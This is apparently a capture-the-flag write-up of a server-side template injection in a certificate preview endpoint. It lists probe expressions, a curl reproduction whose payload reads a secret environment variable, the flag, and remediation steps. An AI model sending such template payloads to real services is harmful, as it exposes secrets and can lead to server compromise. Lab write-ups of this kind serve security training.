# TH-013 — Certificate Template SSTI

**Category:** WEB  
**Application:** EduLab  
**Vulnerability:** Server-Side Template Injection (SSTI)  
**Port:** 9015  
**Status:** Solved — flag confirmed  
**Challenge score shown:** 100  
**Solves shown:** 32

## Objective

The certificate generator accepts user-customizable templates containing placeholders such as `{{ nombre }}`, `{{ curso }}`, and `{{ fecha }}`. The server evaluates the supplied template. The challenge objective was to reach the server-side process secret through that evaluation.

## Endpoint

`POST /api/certificates/preview`

The request body contains a JSON property named `template`.

## Technical findings

The following observations confirmed server-side expression evaluation and access to the Node.js process context:

| Template expression | Observed result |
|---|---|
| `{{ 7 * 7 }}` | `49` |
| `{{ nombre }}` | `ana` |
| `{{ process }}` | `[object process]` |
| `{{ globalThis }}` | `[object global]` |
| `{{ Object.keys(process.env) }}` | Environment variable names, including `SECRET_FLAG` |
| `{{ process.env.FLAG }}` | `undefined` |
| `{{ process.env.SECRET_FLAG }}` | Challenge flag |

The observations are consistent with a JavaScript-based server-side template evaluation context exposing Node.js globals. The evidence does not support identifying the engine as Jinja2.

## Reproduction

Using an authenticated session in the authorized challenge instance:

```bash
curl -sS -b "$COOKIE" \
  -X POST "$BASE/api/certificates/preview" \
  -H "Content-Type: application/json" \
  --data '{"template":"{{ process.env.SECRET_FLAG }}"}'
```

Observed response:

```json
{"rendered":"TH{ssti_plantilla_de_certificado_rce}"}
```

## Flag

`TH{ssti_plantilla_de_certificado_rce}`

## Impact

Untrusted template expressions were evaluated in a server-side context that exposed Node.js process objects. This allowed disclosure of a secret environment variable. Depending on the exposed runtime capabilities, this class of flaw can lead to more extensive server compromise.

## Remediation

- Never evaluate user-supplied templates as executable code.
- Use a genuinely sandboxed template engine with a minimal allowlisted context.
- Prevent access to process objects, global objects, modules, and environment variables.
- Keep secrets inaccessible to components rendering untrusted content.
- Add security tests for template expressions and review the rendering implementation.

## Evidence handling

Only challenge responses needed to establish the vulnerability and retrieve the flag are summarized here. Session cookies and authentication material are intentionally excluded.
